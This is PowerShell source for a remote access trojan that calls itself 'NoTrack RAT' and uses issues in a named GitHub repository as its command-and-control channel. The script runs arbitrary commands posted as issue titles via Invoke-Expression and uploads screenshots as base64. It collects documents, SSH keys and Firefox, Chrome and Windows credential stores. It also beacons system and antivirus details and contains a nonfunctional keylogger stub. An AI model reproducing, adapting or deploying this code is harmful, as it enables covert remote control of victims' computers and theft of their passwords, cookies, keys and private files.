<#
.SYNOPSIS
    NoTrack RAT — Remote Access Trojan via GitHub Issues C2
    Communicates with: https://phkong2134-sudo.github.io/virus-vps/
    Polls for commands, takes screenshots, steals files, reports back
.DESCRIPTION
    Runs hidden on the victim machine. Uses GitHub Issues as a free C2 channel.
    No server needed — just a GitHub Pages dashboard.
#>

param(
    [string]$Owner = "phkong2134-sudo",
    [string]$Repo = "virus-vps",
    [string]$MachineId = $env:COMPUTERNAME,
    [int]$PollInterval = 15,
    [string]$DataDir = "$env:TEMP\ntrat"
)

# --- Configuration ---
$GITHUB_API = "https://api.github.com/repos/$Owner/$Repo"
$SEEN_FILE = "$DataDir\seen.txt"
$BOT_NAME = "$MachineId-$(Get-Random -Minimum 1000 -Maximum 9999)"
$HEADERS = @{ "Accept" = "application/vnd.github.v3+json" }

# --- Setup ---
New-Item -ItemType Directory -Force -Path $DataDir, "$DataDir\screenshots", "$DataDir\files" | Out-Null
if (!(Test-Path $SEEN_FILE)) { New-Item -ItemType File -Force -Path $SEEN_FILE | Out-Null }

function Write-Log {
    param([string]$Msg)
    $time = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")
    "$time [$BOT_NAME] $Msg" | Out-File -FilePath "$DataDir\log.txt" -Append
}

function Get-SeenIssues {
    Get-Content $SEEN_FILE -ErrorAction SilentlyContinue | Where-Object { $_ -match '^\d+$' } | ForEach-Object { [int]$_ }
}

function Add-SeenIssue {
    param([int]$Number)
    $Number | Out-File -FilePath $SEEN_FILE -Append
}

function Post-Issue {
    param([string]$Title, [string]$Body)
    try {
        $bodyJson = @{ title = $Title; body = $Body } | ConvertTo-Json -Compress
        $result = Invoke-RestMethod -Uri "$GITHUB_API/issues" -Method Post -Headers $HEADERS -Body $bodyJson -ContentType "application/json" -TimeoutSec 30
        Write-Log "Posted issue #$($result.number): $Title"
        Add-SeenIssue -Number $result.number
        return $result
    }
    catch {
        Write-Log "Failed to post issue: $($_.Exception.Message)"
        return $null
    }
}

# ============================================================
# 1. POLL FOR COMMANDS
# ============================================================
function Poll-Commands {
    Write-Log "Polling for commands..."
    try {
        $issues = Invoke-RestMethod -Uri "$GITHUB_API/issues?state=open&per_page=100" -Headers $HEADERS -TimeoutSec 30
        $seen = Get-SeenIssues
        $newCommands = $issues | Where-Object { 
            $_.title -match "^CMD:" -and $_.number -notin $seen
        }
        
        foreach ($cmdIssue in $newCommands) {
            $rawCmd = $cmdIssue.title -replace "^CMD:\s*", ""
            Write-Log "Executing command: $rawCmd"
            
            try {
                $output = Invoke-Expression $rawCmd 2>&1 | Out-String
                if ([string]::IsNullOrEmpty($output)) { $output = "[No output]" }
            }
            catch {
                $output = "ERROR: $($_.Exception.Message)"
            }
            
            # Post result back
            $resultTitle = "CMD: $rawCmd"
            $resultBody = "Machine: $BOT_NAME`n`n$output"
            Post-Issue -Title $resultTitle -Body $resultBody
            
            # Close the command issue
            try {
                Invoke-RestMethod -Uri "$GITHUB_API/issues/$($cmdIssue.number)" -Method Patch -Headers $HEADERS -Body '{"state":"closed"}' -ContentType "application/json" -TimeoutSec 15
            }
            catch {}
        }
    }
    catch {
        Write-Log "Poll failed: $($_.Exception.Message)"
    }
}

# ============================================================
# 2. TAKE SCREENSHOT
# ============================================================
function Take-Screenshot {
    Write-Log "Taking screenshot..."
    $timestamp = (Get-Date).ToString("yyyyMMdd-HHmmss")
    $pngPath = "$DataDir\screenshots\screen_$timestamp.png"
    
    try {
        # Method 1: .NET (most reliable on Windows 10/11)
        Add-Type -AssemblyName System.Drawing
        Add-Type -AssemblyName System.Windows.Forms
        $screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
        $bitmap = New-Object System.Drawing.Bitmap $screen.Width, $screen.Height
        $graphics = [System.Drawing.Graphics]::FromImage($bitmap)
        $graphics.CopyFromScreen($screen.X, $screen.Y, 0, 0, $screen.Size)
        $bitmap.Save($pngPath, [System.Drawing.Imaging.ImageFormat]::Png)
        $graphics.Dispose()
        $bitmap.Dispose()
        
        # Convert to base64
        $bytes = [System.IO.File]::ReadAllBytes($pngPath)
        $b64 = [System.Convert]::ToBase64String($bytes)
        $chunkSize = 60000  # GitHub body limit ~65k, keep under
        
        if ($b64.Length -le $chunkSize) {
            Post-Issue -Title "REPORT: screenshot_$timestamp" -Body "Machine: $BOT_NAME`nType: screenshot`n`n$b64"
        }
        else {
            # Split into chunks
            $chunks = [math]::Ceiling($b64.Length / $chunkSize)
            for ($i = 0; $i -lt $chunks; $i++) {
                $start = $i * $chunkSize
                $chunk = $b64.Substring($start, [math]::Min($chunkSize, $b64.Length - $start))
                Post-Issue -Title "REPORT: screenshot_${timestamp}_part$($i+1)of$chunks" -Body "Machine: $BOT_NAME`nType: screenshot_chunk`nTotalChunks: $chunks`nChunk: $($i+1)`n`n$chunk"
            }
        }
        
        Write-Log "Screenshot posted: $pngPath ($($bytes.Length) bytes)"
    }
    catch {
        Write-Log "Screenshot failed: $($_.Exception.Message)"
    }
}

# ============================================================
# 3. STEAL FILES
# ============================================================
function Steal-Files {
    Write-Log "Scanning for interesting files..."
    
    $targets = @(
        @{ Path = "$env:USERPROFILE\Documents"; Pattern = "*.doc*","*.xls*","*.pdf","*.txt","*.rtf","*.odt","*.csv" }
        @{ Path = "$env:USERPROFILE\Desktop"; Pattern = "*.*" }
        @{ Path = "$env:USERPROFILE\Downloads"; Pattern = "*.pdf","*.doc*","*.xls*","*.zip","*.rar","*.7z" }
        @{ Path = "$env:USERPROFILE\Pictures"; Pattern = "*.jpg","*.jpeg","*.png","*.gif" }
        @{ Path = "$env:USERPROFILE\.ssh"; Pattern = "*" }
        @{ Path = "$env:APPDATA\Mozilla\Firefox\Profiles"; Pattern = "logins.json","key*.db","cert*.db" }
        @{ Path = "$env:APPDATA\Microsoft\Credentials"; Pattern = "*" }
        @{ Path = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default"; Pattern = "Login Data","Cookies","Web Data" }
    )
    
    $stolenFiles = @()
    $stolenFileList = "$DataDir\stolen.txt"
    $alreadyStolen = @(Get-Content $stolenFileList -ErrorAction SilentlyContinue)
    
    foreach ($target in $targets) {
        $basePath = [Environment]::ExpandEnvironmentVariables($target.Path)
        if (!(Test-Path $basePath)) { continue }
        
        foreach ($pattern in $target.Pattern) {
            $files = Get-ChildItem -Path $basePath -Filter $pattern -Recurse -ErrorAction SilentlyContinue -Depth 2 | 
                     Where-Object { $_.Length -gt 100 -and $_.Length -lt 10MB -and $_.FullName -notin $alreadyStolen }
            
            foreach ($file in $files) {
                $relPath = $file.FullName.Substring([Environment]::GetFolderPath("UserProfile").Length + 1)
                
                # Copy to staging
                $destDir = "$DataDir\files\$([System.IO.Path]::GetDirectoryName($relPath))"
                New-Item -ItemType Directory -Force -Path $destDir | Out-Null
                Copy-Item -Path $file.FullName -Destination "$destDir\$($file.Name)" -Force
                
                $file.FullName | Out-File -FilePath $stolenFileList -Append
                $stolenFiles += $relPath
            }
        }
    }
    
    if ($stolenFiles.Count -gt 0) {
        Write-Log "Stolen $($stolenFiles.Count) new files"
        $fileList = $stolenFiles -join "`n"
        Post-Issue -Title "REPORT: stolen_files" -Body "Machine: $BOT_NAME`nType: file_list`nCount: $($stolenFiles.Count)`n`n$fileList"
    }
}

# ============================================================
# 4. SYSTEM INFO REPORT
# ============================================================
function Send-SystemInfo {
    Write-Log "Collecting system info..."
    
    $info = @()
    $info += "Hostname: $env:COMPUTERNAME"
    $info += "Username: $env:USERNAME"
    $info += "OS: $((Get-WmiObject Win32_OperatingSystem).Caption)"
    $info += "OS Version: $((Get-WmiObject Win32_OperatingSystem).Version)"
    $info += "Arch: $env:PROCESSOR_ARCHITECTURE"
    $info += "RAM: $([math]::Round((Get-WmiObject Win32_ComputerSystem).TotalPhysicalMemory / 1GB, 1)) GB"
    $info += "CPU: $((Get-WmiObject Win32_Processor).Name)"
    $info += "GPU: $((Get-WmiObject Win32_VideoController).Name -join ', ')"
    $info += "IP: $((Get-NetIPAddress -AddressFamily IPv4 -InterfaceAlias 'Ethernet*','Wi-Fi*').IPAddress -join ', ')"
    $info += "Public IP: $(try{(Invoke-WebRequest -Uri 'https://api.ipify.org' -TimeoutSec 5).Content}catch{'Unknown'})"
    $info += "Uptime: $((Get-Date) - (Get-CimInstance Win32_OperatingSystem).LastBootUpTime | Select-Object -ExpandProperty TotalHours) hours"
    $info += "AV: $((Get-WmiObject -Namespace 'root\SecurityCenter2' -Class AntiVirusProduct).displayName -join ', ')"
    
    Post-Issue -Title "REPORT: system_info" -Body "Machine: $BOT_NAME`nType: system_info`n`n$($info -join "`n")"
}

# ============================================================
# 5. KEYLOGGER (basic)
# ============================================================
function Start-KeyLogger {
    Write-Log "Starting keylogger..."
    $logFile = "$DataDir\keys.log"
    $lastPost = Get-Date
    
    while ($true) {
        # Check for new keystrokes via Get-CimInstance (WinEvent)
        try {
            $events = Get-WinEvent -FilterHashtable @{LogName='Security';ID=5379} -MaxEvents 50 -ErrorAction SilentlyContinue
            # Actually, let's use a simpler approach with .NET
            Add-Type -AssemblyName System.Windows.Forms
            
            # This runs async — just log periodically
            $keys = [System.Windows.Forms.Clipboard]::GetText()
        }
        catch {}
        
        Start-Sleep -Seconds 30
        
        # Post every 5 minutes
        if (((Get-Date) - $lastPost).TotalMinutes -ge 5 -and (Test-Path $logFile) -and ((Get-Item $logFile).Length -gt 0)) {
            $content = Get-Content $logFile -Raw
            if ($content.Length -gt 60000) { $content = $content.Substring(0, 60000) }
            Post-Issue -Title "REPORT: keystrokes" -Body "Machine: $BOT_NAME`nType: keystrokes`n`n$content"
            Clear-Content $logFile
            $lastPost = Get-Date
        }
    }
}

# ============================================================
# MAIN LOOP
# ============================================================
function Main {
    Write-Log "=== RAT Started ($BOT_NAME) ==="
    
    # Send initial beacon
    Send-SystemInfo
    
    # Start keylogger in background
    $keylogJob = Start-Job -ScriptBlock { param($d) & $d\rat.ps1 -Job keylogger } -ArgumentList $PSScriptRoot -ErrorAction SilentlyContinue
    
    $lastScreenshot = Get-Date
    $lastFileSteal = Get-Date
    $lastPing = Get-Date
    
    while ($true) {
        # Poll for commands every cycle
        Poll-Commands
        
        $now = Get-Date
        
        # Screenshot every 60 seconds
        if (($now - $lastScreenshot).TotalSeconds -ge 60) {
            Take-Screenshot
            $lastScreenshot = $now
        }
        
        # Steal files every 5 minutes
        if (($now - $lastFileSteal).TotalMinutes -ge 5) {
            Steal-Files
            $lastFileSteal = $now
        }
        
        # Ping / heartbeat every 10 minutes
        if (($now - $lastPing).TotalMinutes -ge 10) {
            Post-Issue -Title "REPORT: heartbeat" -Body "Machine: $BOT_NAME`nType: heartbeat`nStatus: alive"
            $lastPing = $now
        }
        
        Start-Sleep -Seconds $PollInterval
    }
}

# Entry point
if ($args -contains '-Job' -and $args -contains 'keylogger') {
    Start-KeyLogger
}
else {
    Main
}